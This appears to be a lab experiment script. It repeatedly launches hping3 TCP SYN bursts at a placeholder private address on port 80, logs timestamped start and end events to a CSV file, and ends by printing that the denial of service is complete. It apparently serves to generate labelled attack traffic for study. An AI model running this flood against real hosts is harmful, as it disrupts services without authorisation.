# chmod +x capture.py
# sudo ./capture.py

import csv
import subprocess
import sys
import time
from datetime import datetime, timezone

TARGET = "192.168.X.X"
PORT = "80"

DURATION = 10
INTERVAL = 30
CYCLES = 10

LOG_FILE = "experiment_log.csv"


def utc_timestamp_ms():
    now = datetime.now(timezone.utc)
    return now.strftime("%Y-%m-%dT%H:%M:%S.") + f"{now.microsecond // 1000:03d}Z"


def main():
    with open(LOG_FILE, "w", newline="", encoding="utf-8") as f:
        writer = csv.writer(f)
        writer.writerow(["timestamp", "cycle", "event", "type"])

    for cycle in range(1, CYCLES + 1):
        start_time = time.monotonic()

        print(f"Cycle {cycle}: Test started")

        with open(LOG_FILE, "a", newline="", encoding="utf-8") as f:
            writer = csv.writer(f)
            writer.writerow([utc_timestamp_ms(), cycle, "start", "TCP_SYN"])

        cmd = [
            "timeout",
            "-s",
            "INT",
            f"{DURATION}s",
            "hping3",
            "-S",
            "-p",
            str(PORT),
            "-i",
            "u100000",
            "-q",
            TARGET,
        ]

        try:
            proc = subprocess.run(cmd, check=False)
            status = proc.returncode
        except OSError as exc:
            print(f"Failed to execute command: {exc}", file=sys.stderr)
            sys.exit(1)

        if status not in (0, 124, 130):
            sys.exit(status)

        with open(LOG_FILE, "a", newline="", encoding="utf-8") as f:
            writer = csv.writer(f)
            writer.writerow([utc_timestamp_ms(), cycle, "end", "TCP_SYN"])

        print(f"Cycle {cycle}: Test finished")

        elapsed = time.monotonic() - start_time
        remaining = INTERVAL - elapsed
        if remaining > 0:
            time.sleep(remaining)

    print(" Denial of service completed.")


if __name__ == "__main__":
    main()
